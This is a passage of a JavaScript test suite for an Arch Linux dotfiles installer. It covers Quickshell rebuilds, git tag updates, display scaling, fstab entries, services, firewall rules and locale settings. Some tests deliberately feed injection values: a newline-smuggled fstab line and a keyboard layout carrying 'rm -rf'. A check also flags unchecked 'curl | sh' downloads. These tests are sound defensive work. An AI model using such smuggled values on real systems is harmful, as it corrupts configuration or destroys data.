    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("sell: quickshell built on another Qt at install time → rebuilt then and there (a clean install leaves nothing to fix); only a failed rebuild is said (summary + the step the shell shows) (audit 3 R3#7)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qsqt2-"));
    try {
        const qs = path.join(d, "quickshell"), warn = path.join(d, "warn"), state = path.join(d, "state"), rb = path.join(d, "rebuild.sh");
        const built = v => fs.writeFileSync(qs, Buffer.concat([Buffer.from([0x7f, 0x45, 0, 1]), Buffer.from("x\0" + v + "\0Qt\0")]));
        fs.writeFileSync(path.join(d, "pacman"), '#!/bin/sh\necho "qt6-base 6.12.1-1.1"\n', { mode: 0o755 });
        const go = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; root_write() { cat > /dev/null; }; as_root() { :; }; qs_rebuild_now() { bash "$DOT_QS_REBUILD"; }; quickshell_qt_hook`], { encoding: "utf8", env: { ...process.env, PATH: d + ":" + process.env.PATH, DOT: root, SELL_QS_BIN: qs, DOT_QS_REBUILD: rb, DOT_DRY: "0", DOT_WARNFILE: warn, XDG_STATE_HOME: state } });
        const steps = path.join(state, "hoangducdt-dot/next-steps");
        // the rebuild works: the binary now matches → no warning, no step left
        built("6.12.0");
        fs.writeFileSync(rb, `printf 'x\\0006.12.1\\000' > "${qs}"\n`);
        let r = go();
        assert.equal(r.status, 0, r.stderr);
        assert.match(r.stdout, /build lại cho khớp/);
        assert.ok(!fs.existsSync(warn) || !/6\.12/.test(fs.readFileSync(warn, "utf8")), "no warning");
        assert.ok(!fs.existsSync(steps), "no step left");
        // the rebuild fails (no network…): said, and the step the shell shows
        built("6.12.0");
        fs.writeFileSync(rb, "exit 1\n");
        r = go();
        assert.equal(r.status, 0, r.stderr);
        assert.match(fs.readFileSync(warn, "utf8"), /6\.12\.0/);
        assert.match(r.stderr, /rebuild-quickshell\.sh/);
        assert.doesNotMatch(r.stderr, /@DOT@/);
        assert.equal(fs.readFileSync(steps, "utf8"), "quickshell-rebuild\n");
        // same Qt: nothing run
        built("6.12.1");
        fs.writeFileSync(rb, `echo RAN >&2\n`);
        assert.doesNotMatch(go().stderr, /RAN/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("network: static IPv4 with DNS 'auto' → the gateway answers DNS (never an empty ipv4.dns: no name lookups on an IPv4-only network) (audit 3 R3#10)", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    const out = runMod("network", { IFACE: "enp5s0", LAN_NAME: "Lan", STATIC_IPV4: "192.0.2.50/24", GATEWAY_IPV4: "192.0.2.1", DNS_PROVIDER: "auto", DNS_OVER_TLS: "no" }, { ip });
    assert.match(out, /ipv4.method manual ipv4.addresses 192.0.2.50\/24 ipv4.gateway 192.0.2.1 .*ipv4.dns 192.0.2.1/);
});

test("sell: this installer checked out at a release tag installs the shell at the same tag (no SELL_REF needed); a branch → the shell's default branch (audit 3 R2#7)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-ref-"));
    try {
        const dot = path.join(d, "dot");
        fs.mkdirSync(dot);
        const g = (...a) => spawnSync("git", ["-C", dot, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        g("init", "-q", "-b", "main"); fs.writeFileSync(path.join(dot, "f"), "1"); g("add", "-A"); g("commit", "-qm", "1");
        const go = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; quickshell_qt_hook() { :; }; main`], { encoding: "utf8", env: { ...process.env, HOME: d, DOT: dot, SELL_DIR: path.join(d, "sell"), SELL_REF: "", DOT_DRY: "1" } });
        assert.doesNotMatch(go().stdout, /checkout -q --detach/);
        g("tag", "v1.2.0");
        assert.match(go().stdout, /checkout -q --detach v1\.2\.0/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// audit 5 R1#1: the installer cloned at a release put the shell at the same tag (HEAD detached);
// the next --update (the installer past the tag now) ran `git pull --ff-only` on a detached HEAD —
// an error, only a warning, "updated" said: the shell stuck at its first release for good.
test("sell: installed from a tag, then updated from the branch → the shell back on its default branch, at the new commit (audit 5 R1#1)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-seltag-"));
    try {
        const up = path.join(d, "upstream"), dir = path.join(d, "sell");
        const g = (cwd, ...a) => spawnSync("git", ["-C", cwd, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        fs.mkdirSync(up); g(up, "init", "-q", "-b", "main");
        fs.writeFileSync(path.join(up, "f"), "1"); g(up, "add", "-A"); g(up, "commit", "-qm", "1"); g(up, "tag", "v1.0.0");
        assert.equal(g(d, "clone", "-q", up, dir).status, 0);
        g(dir, "checkout", "-q", "--detach", "v1.0.0");
        fs.writeFileSync(path.join(up, "f"), "2"); g(up, "commit", "-qam", "2");
        const want = g(up, "rev-parse", "HEAD").stdout.trim();
        const go = (ref) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; sell_update "$1" "$2"`, "x", dir, ref],
            { encoding: "utf8", env: { ...process.env, HOME: d, DOT_DRY: "0", DOT_WARNFILE: path.join(d, "warn") } });
        let r = go("");
        assert.equal(r.status, 0, r.stderr);
        assert.equal(g(dir, "rev-parse", "HEAD").stdout.trim(), want, "at the newest commit\n" + r.stdout + r.stderr);
        assert.equal(g(dir, "symbolic-ref", "--short", "HEAD").stdout.trim(), "main", "on the branch again");
        assert.ok(!fs.existsSync(path.join(d, "warn")), "no warning");
        // a pull that really fails (the clone's branch went its own way): a soft failure, the module "warn"
        fs.writeFileSync(path.join(dir, "f"), "local"); g(dir, "commit", "-qam", "local");
        fs.writeFileSync(path.join(up, "f"), "3"); g(up, "commit", "-qam", "3");
        r = go("");
        assert.match(fs.readFileSync(path.join(d, "warn"), "utf8"), /Không cập nhật được shell/);
        // a ref given (a release of the installer): that tag, detached, as before
        r = go("v1.0.0");
        assert.equal(g(dir, "describe", "--exact-match", "--tags", "HEAD").stdout.trim(), "v1.0.0", r.stderr);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// a release tag moved to a newer commit upstream (re-tagged): `git fetch --tags` keeps the clone's
// own copy of the tag (never clobbers it), so --update checked the old commit out again and the
// shell stayed on the old release while the tag on GitHub named the new one
test("sell: the release tag moved upstream → --update follows it to the new commit", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-retag-"));
    try {
        const up = path.join(d, "upstream"), dir = path.join(d, "sell");
        const g = (cwd, ...a) => spawnSync("git", ["-C", cwd, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        fs.mkdirSync(up); g(up, "init", "-q", "-b", "main");
        fs.writeFileSync(path.join(up, "f"), "1"); g(up, "add", "-A"); g(up, "commit", "-qm", "1"); g(up, "tag", "v1.0.0");
        assert.equal(g(d, "clone", "-q", up, dir).status, 0);
        g(dir, "checkout", "-q", "--detach", "v1.0.0");
        fs.writeFileSync(path.join(up, "f"), "2"); g(up, "commit", "-qam", "2"); g(up, "tag", "-f", "v1.0.0");
        const want = g(up, "rev-parse", "HEAD").stdout.trim();
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; sell_update "$1" v1.0.0`, "x", dir],
            { encoding: "utf8", env: { ...process.env, HOME: d, DOT_DRY: "0", DOT_WARNFILE: path.join(d, "warn") } });
        assert.equal(r.status, 0, r.stderr);
        assert.equal(g(dir, "rev-parse", "HEAD").stdout.trim(), want, "at the tag's new commit\n" + r.stdout + r.stderr);
        assert.ok(!fs.existsSync(path.join(d, "warn")), "no warning");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("ui_scale: the installer window and the login screen follow the screen's pixel density (built-in panel first) (audit 3 R3#9)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-dpi-"));
    try {
        const con = (n, st, mode, wcm, hcm) => {
            const c = path.join(d, n); fs.mkdirSync(c);
            fs.writeFileSync(path.join(c, "status"), st + "\n"); fs.writeFileSync(path.join(c, "modes"), mode ? mode + "\n" : "");
            const e = Buffer.alloc(128); e[21] = wcm; e[22] = hcm; fs.writeFileSync(path.join(c, "edid"), e);
        };
        const scale = () => spawnSync("bash", ["-c", '. "$T_ROOT/lib/common.sh"; ui_scale "$T_D"'], { encoding: "utf8", env: { ...process.env, T_D: d } }).stdout.trim();
        con("card1-DP-1", "connected", "2560x1080", 67, 28);
        assert.equal(scale(), "1");
        con("card1-eDP-1", "connected", "2880x1800", 30, 19);          // a 13.3" 3K laptop panel: ~244 dpi
        assert.equal(scale(), "2");
        fs.rmSync(path.join(d, "card1-eDP-1"), { recursive: true });
        con("card1-eDP-1", "connected", "1920x1200", 30, 19);          // ~163 dpi
        assert.equal(scale(), "1.25");
        fs.rmSync(path.join(d, "card1-eDP-1"), { recursive: true });
        con("card1-HDMI-A-1", "connected", "3840x2160", 0, 0);         // a TV / projector: no size → 1
        fs.rmSync(path.join(d, "card1-DP-1"), { recursive: true });
        assert.equal(scale(), "1");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("login: on a HiDPI panel the greeter gets Qt's scale (weston kiosk scales nothing) (audit 3 R3#9)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-dpi2-"));
    try {
        const c = path.join(d, "card1-eDP-1"); fs.mkdirSync(c);
        fs.writeFileSync(path.join(c, "status"), "connected\n"); fs.writeFileSync(path.join(c, "modes"), "2880x1800\n");
        const e = Buffer.alloc(128); e[21] = 30; e[22] = 19; fs.writeFileSync(path.join(c, "edid"), e);
        const out = runMod("login", {}, {}, { DOT_DRM_SYS: d });
        assert.match(out, /zz-hoangducdt-wayland\.conf: .*QT_SCALE_FACTOR=2/);
        assert.match(fs.readFileSync(path.join(root, "install.sh"), "utf8"), /QT_SCALE_FACTOR="\$\(ui_scale\)" (?:\w+=\S+ )*cage/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// audit 5 R3#5: the background rebuild (a C++/Qt build, ninja on every core) had only Nice=10 —
// 10.1 GB RAM at its peak on a 16-thread machine, 5.4 GB + swap on an 8 GB VM, at each Qt patch
// release. Now the unit holds it (MemoryHigh 60 % of RAM, CPU only when idle) and the build's jobs
// follow the RAM (~1 GiB a job within 60 % of it), never more than the cores.
test("Quickshell rebuild: the root unit limits memory/CPU; the build's job count follows the RAM (audit 5 R3#5)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qsres-"));
    try {
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"
root_write() { cat > "${d}/$(basename "$1")"; }; as_root() { :; }
quickshell_qt_hook`], { encoding: "utf8", env: { ...process.env, DOT: root, HOME: d, DOT_DRY: "0", SELL_QS_BIN: path.join(d, "none") } });
        assert.equal(r.status, 0, r.stderr);
        const unit = fs.readFileSync(path.join(d, "hoangducdt-quickshell-rebuild.service"), "utf8");
        assert.match(unit, /^MemoryHigh=60%$/m, unit);
        assert.match(unit, /^CPUWeight=idle$/m);
        assert.match(unit, /^IOSchedulingClass=idle$/m);
        const jobs = (kb, n) => spawnSync("bash", [path.join(root, "scripts/rebuild-quickshell.sh"), "--jobs", String(kb), String(n)], { encoding: "utf8" }).stdout.trim();
        assert.equal(jobs(8000000, 16), "4");       // 8 GB
        assert.equal(jobs(16000000, 16), "9");      // 16 GB
        assert.equal(jobs(64000000, 16), "16");     // never past the cores
        assert.equal(jobs(1000000, 4), "1");        // at least one
        const rb = fs.readFileSync(path.join(root, "scripts/rebuild-quickshell.sh"), "utf8");
        assert.match(rb, /as_user env MAKEFLAGS="-j\$jobs" CMAKE_BUILD_PARALLEL_LEVEL="\$jobs" makepkg --noconfirm --cleanbuild --force/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("rebuild-quickshell: the rebuilt package's release is above the installed one (else pacman -Syu puts the old-Qt build back) (4.12 M#1)", () => {
    const rel = (i, o) => spawnSync("bash", [path.join(root, "scripts/rebuild-quickshell.sh"), "--rel-above", i, o], { encoding: "utf8" }).stdout.trim();
    // makepkg accepts only integer[.integer] (a 3-part "1.1.1" stops the build)
    assert.equal(rel("0.3.2-1.1", "1"), "1.2");
    assert.equal(rel("0.3.2-1", "1"), "1.1");
    assert.equal(rel("0.3.2-2.9", "1"), "2.10");
    assert.equal(rel("", "1"), "1");
    for (const r of ["1.2", "1.1", "2.10"]) assert.match(r, /^[0-9]+(\.[0-9]+)?$/);
    for (const [a, b] of [["0.3.2-1.2", "0.3.2-1.1"], ["0.3.2-1.1", "0.3.2-1"], ["0.3.2-2.10", "0.3.2-2.9"]]) {
        const v = spawnSync("vercmp", [a, b], { encoding: "utf8" });
        if (v.status === 0) assert.equal(v.stdout.trim(), "1");
    }
});

test("rebuild-quickshell: build deps installed with the install's sudo ticket — never makepkg --syncdeps, whose `sudo -k` asks the password again and times out inside the installer", asUser, () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qsrb-"));
    try {
        const log = path.join(d, "calls"), bin = path.join(d, "bin");
        fs.mkdirSync(bin);
        const fake = (n, body) => fs.writeFileSync(path.join(bin, n), "#!/bin/bash\n" + body + "\n", { mode: 0o755 });
        fake("git", `echo "git $*" >> "${log}"; [ "$1" = ls-remote ] && { printf 'x\\trefs/tags/0.3.2-1\\n'; exit 0; }; mkdir -p "\${@: -1}"; printf 'pkgver=0.3.2\\npkgrel=1\\n' > "\${@: -1}/PKGBUILD"`);
        fake("makepkg", `echo "makepkg $*" >> "${log}"
case "$*" in
  *--printsrcinfo*) printf 'pkgbase = quickshell\\n\\tpkgver = 0.3.2\\n\\tmakedepends = cmake\\n\\tmakedepends = ninja\\n\\tcheckdepends = catch2\\n\\tdepends = qt6-base>=6.12\\n\\tdepends_x86_64 = vulkan-icd-loader\\n\\toptdepends = foo: bar\\n\\npkgname = quickshell\\n' ;;
  *--packagelist*) echo "$PWD/quickshell-0.3.2-1.2-x86_64.pkg.tar.zst" ;;
  *) touch quickshell-0.3.2-1.2-x86_64.pkg.tar.zst ;;
esac`);
        fake("sudo", `echo "sudo $*" >> "${log}"; [ "$1" = -k ] && exit 1; "$@"`);
        fake("bsdtar", `case "$1" in -xOf) echo "pkgname = quickshell" ;; -tf) echo usr/bin/quickshell ;; -tvf) echo "-rwxr-xr-x 0 root root 0 Jan 1 2026 usr/bin/quickshell" ;; esac`);
        fake("pacman", `echo "pacman $*" >> "${log}"; [ "$1" = -Q ] && echo "quickshell 0.3.2-1.1"; true`);
        const r = spawnSync("bash", [path.join(root, "scripts/rebuild-quickshell.sh"), "--keep", path.join(d, "w")], { encoding: "utf8", env: { ...process.env, PATH: bin + ":/usr/bin:/bin" } });
        const calls = fs.readFileSync(log, "utf8");
        assert.equal(r.status, 0, r.stderr + calls);
        assert.doesNotMatch(calls, /^makepkg .*(--syncdeps|-s\b)/m);
        const dep = calls.split("\n").find(l => /^sudo pacman -S /.test(l));
        assert.ok(dep, calls);
        for (const p of ["cmake", "ninja", "catch2", "qt6-base>=6.12", "vulkan-icd-loader"]) assert.ok(dep.split(" ").includes(p), p + ": " + dep);
        assert.doesNotMatch(dep, /foo/);
        assert.match(dep, /--needed/);
        assert.match(calls, /^sudo pacman -U --noconfirm .*quickshell-0\.3\.2-1\.2/m);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// after a Qt update the machine rebuilds quickshell by itself — nobody is asked to build: the pacman
// hook starts a root service (pacman's lock is still held in the hook), which waits for the lock,
// builds as the user (makepkg refuses root) and installs the package
test("sell: the Qt hook starts the background rebuild; a root service runs the root-owned rebuild for the user", () => {
    const out = runMod("sell", {}, {});
    assert.match(out, /hoangducdt-quickshell-qt\.hook/);
    assert.match(out, /\/usr\/local\/lib\/hoangducdt-dot\/rebuild-quickshell\.sh/);
    assert.match(out, /\/etc\/systemd\/system\/hoangducdt-quickshell-rebuild\.service/);
    // (the hook's and the unit's text: lib/qshook.sh, written by the module, compared by --doctor)
    const mod = fs.readFileSync(path.join(root, "lib/qshook.sh"), "utf8");
    assert.match(mod, /Exec = \/bin\/sh \$QSH_CHK --hook/);
    assert.match(mod, /ExecStart=\/bin\/bash \$QSH_RB --auto"/);
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-qshook-"));
    try {
        const bin = path.join(d, "quickshell"), log = path.join(d, "calls");
        fs.writeFileSync(bin, Buffer.concat([Buffer.from([0x7f, 0x45, 0, 1]), Buffer.from("x\0" + "6.12.0" + "\0Qt\0")]));
        fs.writeFileSync(path.join(d, "pacman"), '#!/bin/sh\necho "qt6-base 6.12.1-1.1"\n', { mode: 0o755 });
        fs.writeFileSync(path.join(d, "systemctl"), `#!/bin/sh\necho "systemctl $*" >> "${log}"\n`, { mode: 0o755 });
        const r = spawnSync("sh", [path.join(root, "scripts/quickshell-qt-check.sh"), "--hook", bin], { encoding: "utf8", env: { ...process.env, PATH: d + ":" + process.env.PATH, LANG: "vi_VN.UTF-8", LC_ALL: "", LC_MESSAGES: "" } });
        assert.equal(r.status, 0);
        assert.match(fs.readFileSync(log, "utf8"), /systemctl start --no-block hoangducdt-quickshell-rebuild\.service/);
        assert.match(r.stdout, /tự build lại/);
        assert.doesNotMatch(r.stdout, /rebuild-quickshell\.sh/, "nothing for the user to run");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// (rebuild-quickshell --auto as root: tests/qsrebuild.test.js)

test("drives: a mount point holding a newline or another control character is refused — never a second fstab line (audit 3 R2#15)", () => {
    const LSBLK = "printf '{\"blockdevices\":[{\"name\":\"sdb1\",\"uuid\":\"DDDD\",\"fstype\":\"ext4\",\"label\":\"Data\",\"size\":\"1T\",\"mountpoints\":[null],\"type\":\"part\",\"pkname\":\"sdb\"}]}'";
    const out = runMod("drives", { DRIVES: "DDDD=/mnt/x\nUUID=EVIL /etc auto defaults 0 0" }, { lsblk: LSBLK });
    assert.doesNotMatch(out, /fstab \+=.*(EVIL|\/mnt\/x)/);
    assert.match(out, /Bỏ qua nơi gắn không hợp lệ/);
});

test("services: a network run by iwd / systemd-networkd is left alone; profile-sync-daemon can be turned off (audit 3 R3#17, R5#8)", () => {
    let out = runMod("services", { PSD: "no", FIREWALL: "no" }, { systemctl: 'case "$*" in *"is-enabled iwd.service"*) exit 0 ;; *is-enabled*) exit 1 ;; esac; echo "REAL CALL systemctl $*" >&2; exit 0' });
    assert.doesNotMatch(out, /enable.*NetworkManager/);
    assert.match(out, /do iwd quản lý/);
    assert.match(out, /profile-sync-daemon: không bật/);
    out = runMod("services", { FIREWALL: "no" }, { systemctl: 'case "$*" in *is-enabled*) exit 1 ;; esac; exit 0' });
    assert.match(out, /NetworkManager/);
    assert.match(out, /systemctl --user enable psd\.service/);
});

test("ollama: ROCm only for Navi 21 / 3x / 4x — RX 6700/6600/6500 (Navi 22/23/24) get Vulkan (audit 3 R3#18)", () => {
    const m = fs.readFileSync(path.join(root, "modules/80-ollama.sh"), "utf8");
    const re = new RegExp(m.match(/grep -qiE '(navi [^']+)'/)[1], "i");
    assert.ok(re.test("Navi 21 [Radeon RX 6800]") && re.test("Navi 31 [Radeon RX 7900]") && re.test("Navi 48"));
    assert.ok(!re.test("Navi 22 [Radeon RX 6700]") && !re.test("Navi 23") && !re.test("Navi 24"));
});

test("drives: a fstab line findmnt --verify reports a parse error for is not written; data drives get a boot device timeout (5.5 A4)", () => {
    const LSBLK = "printf '{\"blockdevices\":[{\"name\":\"sdb1\",\"uuid\":\"DDDD\",\"fstype\":\"ext4\",\"label\":\"Data\",\"size\":\"1T\",\"mountpoints\":[null],\"type\":\"part\",\"pkname\":\"sdb\"}]}'";
    let out = runMod("drives", { DRIVES: "DDDD=/mnt/Data" }, { lsblk: LSBLK, findmnt: 'case "$*" in *--verify*) echo "1 parse errors, 0 errors, 0 warnings" ;; esac; exit 1' });
    assert.doesNotMatch(out, /fstab \+=/);
    assert.match(out, /lỗi cú pháp/);
    out = runMod("drives", { DRIVES: "DDDD=/mnt/Data" }, { lsblk: LSBLK, findmnt: 'case "$*" in *--verify*) echo "0 parse errors, 2 errors, 0 warnings" ;; esac; exit 1' });
    assert.match(out, /fstab \+= UUID=DDDD \/mnt\/Data auto .*x-systemd\.device-timeout=10s/);
});

test("pkg_install: a batch that fails while the network is down is tried again whole once it answers (5.5 A10); base ranks the mirrors when the list is old", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-retry-"));
    try {
        const bin = path.join(d, "bin"), log = path.join(d, "pacman.log"), n = path.join(d, "n"); fs.mkdirSync(bin);
        // pacman -S fails the first time only (-Sp: both are repo packages); curl answers
        fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\nexec "$@"\n', { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "pacman"), `#!/bin/sh\n[ "$1" = -Sp ] && exit 0\necho "$*" >> "${log}"\n[ -f "${n}" ] && exit 0\ntouch "${n}"; exit 1\n`, { mode: 0o755 });
        // curl: down the first time, then up
        fs.writeFileSync(path.join(bin, "curl"), `#!/bin/sh\n[ -f "${d}/up" ] && exit 0\ntouch "${d}/up"; exit 7\n`, { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "sleep"), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; pkg_install a b`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT_DRY: "0" } });
        assert.equal(r.status, 0, r.stderr);
        assert.deepEqual(fs.readFileSync(log, "utf8").trim().split("\n").map(l => l.split(" ").slice(-2).join(" ")), ["a b", "a b"], "the batch again, not one by one");
        // the network fine all along: a failed batch is not the network — no second try of it
        fs.rmSync(n); fs.writeFileSync(log, ""); fs.writeFileSync(path.join(bin, "curl"), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "pacman"), `#!/bin/sh\n[ "$1" = -Sp ] && exit 0\n[ "$1" = -S ] && echo "$*" >> "${log}"\nexit 1\n`, { mode: 0o755 });
        spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; pkg_install a b`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT_DRY: "0" } });
        assert.equal(fs.readFileSync(log, "utf8").split("\n").filter(l => / a b$/.test(l)).length, 1);
        assert.match(fs.readFileSync(path.join(root, "modules/10-base.sh"), "utf8"), /find "\$ml" -mtime -14[\s\S]*cachyos-rate-mirrors[\s\S]*reflector --latest 20/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("base: the CPU's microcode and Intel Smart Sound firmware only on the hardware that needs them (5.5 A8)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-hw-"));
    try {
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        const hw = (cpu, lspci) => {
            fs.writeFileSync(path.join(d, "cpuinfo"), `processor\t: 0\nvendor_id\t: ${cpu}\n`);
            fs.writeFileSync(path.join(bin, "lspci"), `#!/bin/sh\necho '${lspci}'\n`, { mode: 0o755 });
            return spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/10-base.sh"; hw_pkgs`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, DOT_CPUINFO: path.join(d, "cpuinfo") } }).stdout.trim().split("\n").filter(x => x);
        };
        assert.deepEqual(hw("AuthenticAMD", "00:1f.3 Audio device: Advanced Micro Devices Family 17h HD Audio"), ["amd-ucode"]);
        assert.deepEqual(hw("GenuineIntel", "00:1f.3 Multimedia audio controller: Intel Corporation Cannon Lake PCH cAVS"), ["intel-ucode", "sof-firmware"]);
        assert.deepEqual(hw("Other", "nothing"), []);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("services: SSD TRIM, SMART and firmware checks (not in a VM), an OOM killer and zram only when missing (5.6 B6)", () => {
    const sc = 'case "$*" in *is-enabled*) exit 1 ;; esac; echo "REAL CALL systemctl $*" >&2; exit 0';
    let out = runMod("services", { FIREWALL: "no" }, { systemctl: sc, lsblk: "echo 0", "systemd-detect-virt": "exit 1", swapon: ":" }, { DOT_ZRAM_CONFS: "/nonexistent/zram.conf" });
    for (const x of [/enable fstrim\.timer/, /smartmontools fwupd/, /enable --now smartd\.service/, /enable --now fwupd-refresh\.timer/, /enable --now systemd-oomd\.service/, /zram-generator\.conf/])
        assert.match(out, x);
    out = runMod("services", { FIREWALL: "no" }, { systemctl: 'case "$*" in *is-enabled*) exit 0 ;; esac; exit 0', lsblk: "echo 1", "systemd-detect-virt": "exit 0", swapon: "echo /dev/zram0" });
    for (const x of [/fstrim/, /smartd/, /fwupd/, /systemd-oomd/, /zram-generator\.conf/]) assert.doesNotMatch(out, x);
});

test("printing: CUPS on demand (socket), the add-printer window, common drivers, network printers found (5.6 B7)", () => {
    const out = runMod("printing", {}, {});
    assert.match(out, /cups .*system-config-printer .*gutenprint hplip avahi/);
    assert.match(out, /enable cups\.socket/);
    assert.match(out, /enable --now avahi-daemon\.service/);
    assert.match(spawnSync("bash", [path.join(root, "engine/run.sh"), "--list"], { encoding: "utf8" }).stdout, /printing/);
});

// 4.17 (survey I2): KDE Connect — off by default, its ports opened to private networks only, the
// daemon started with the session (niri runs no XDG autostart), a warning about what a phone can do
test("kdeconnect: off by default; ports 1714-1764 tcp+udp only from private networks; daemon at login; warned", () => {
    const out = runMod("kdeconnect", {}, { ufw: "exit 0" });
    assert.match(out, /pkg_install|pacman|paru/i);
    assert.match(out, /kdeconnect/);
    for (const net of ["192.168.0.0/16", "10.0.0.0/8", "172.16.0.0/12"])
        for (const proto of ["tcp", "udp"])
            assert.match(out, new RegExp("ufw allow from " + escRe(net) + " to any port 1714:1764 proto " + proto));
    assert.doesNotMatch(out, /ufw allow (?!from )[^\n]*1714/, "never open to everyone");
    // audit 6 R4 F2: /usr/lib/kdeconnectd does not exist (the package has /usr/bin/kdeconnectd; the daemon
    // starts by XDG autostart / D-Bus anyway): the tray icon is what the session starts
    assert.match(out, /autostart\.local\.kdl \+= kdeconnect: .*exec kdeconnect-indicator"/);
    assert.doesNotMatch(out, /\/usr\/lib\/kdeconnectd/);
    const src = fs.readFileSync(path.join(root, "modules/71-kdeconnect.sh"), "utf8");
    assert.match(src, /^# default: off$/m);
    assert.match(src, /^# warn: /m);
});

test("downloads outside pacman are checked: a file fetched with curl in a module is followed by sha256sum / sha512sum -c, or named in the list of reasoned exceptions (5.6 B10)", () => {
    // (git clones carry their own object hashes; makepkg checks a PKGBUILD's sums)
    const EXCEPT = { "81-claude.sh": "claude.ai/install.sh changes with every release (no hash to pin); it verifies the binary it downloads against its manifest's checksum" };
    for (const f of fs.readdirSync(path.join(root, "modules")).filter(f => f.endsWith(".sh"))) {
        const src = fs.readFileSync(path.join(root, "modules", f), "utf8").split("\n").filter(l => !/^\s*#/.test(l)).join("\n");
        if (!/\bcurl\b[^\n]*(-o\b|\|\s*(ba)?sh)/.test(src) || EXCEPT[f]) continue;
        assert.match(src, /sha(256|512)sum -c/, f + ": a download without a checksum");
    }
    assert.match(fs.readFileSync(path.join(root, "modules/81-claude.sh"), "utf8"), /# .*(manifest|checksum)/i, "the exception says why in the module too");
});

test("locale: language, time zone and keyboard set through localectl / timedatectl, files saved first; empty / keep changes nothing; bad values refused (5.6 B8)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-loc-"));
    try {
        const lg = path.join(d, "locale.gen"); fs.writeFileSync(lg, "#en_US.UTF-8 UTF-8\n#vi_VN.UTF-8 UTF-8\n");
        let out = runMod("locale", { SYS_LOCALE: "vi_VN.UTF-8", TIMEZONE: "Asia/Ho_Chi_Minh", KB_LAYOUT: "us,vn" }, {}, { DOT_LOCALE_GEN: lg });
        for (const x of [/locale-gen/, /localectl set-locale LANG=vi_VN\.UTF-8/, /timedatectl set-timezone Asia\/Ho_Chi_Minh/, /timedatectl set-ntp true/, /localectl set-x11-keymap us,vn/, /sao lưu \/etc\/localtime/])
            assert.match(out, x);
        out = runMod("locale", {}, {});
        assert.doesNotMatch(out, /localectl|timedatectl/);
        out = runMod("locale", { TIMEZONE: "Mars/Olympus" }, {});
        assert.match(out, /Múi giờ không có/);
        out = runMod("locale", { KB_LAYOUT: "us;rm -rf" }, {});
        assert.match(out, /không hợp lệ/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("laptop: lid actions written for logind; hibernate only when logind says it can, else suspend with a warning; on by itself only with a battery (5.6 B9)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-lid-"));
    try {
        const sys = path.join(d, "sys"); fs.mkdirSync(path.join(sys, "class/power_supply"), { recursive: true });
        const det = () => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/93-laptop.sh"; detect && echo on || echo off`], { encoding: "utf8", env: { ...process.env, DOT_SYS: sys } }).stdout.trim();
        assert.equal(det(), "off");
        fs.mkdirSync(path.join(sys, "class/power_supply/BAT0"));
        assert.equal(det(), "on");
        let out = runMod("laptop", { LID_ACTION: "hibernate", LID_ACTION_AC: "lock" }, { busctl: "echo 's \"na\"'" });
        assert.match(out, /zz-hoangducdt-lid\.conf/);
        assert.match(out, /Gập nắp: suspend \(pin\), lock \(cắm sạc\)/);
        assert.match(out, /chưa ngủ đông được/);
        out = runMod("laptop", { LID_ACTION: "hibernate", LID_ACTION_AC: "suspend" }, { busctl: "echo 's \"yes\"'" });
        assert.match(out, /Gập nắp: hibernate \(pin\)/);
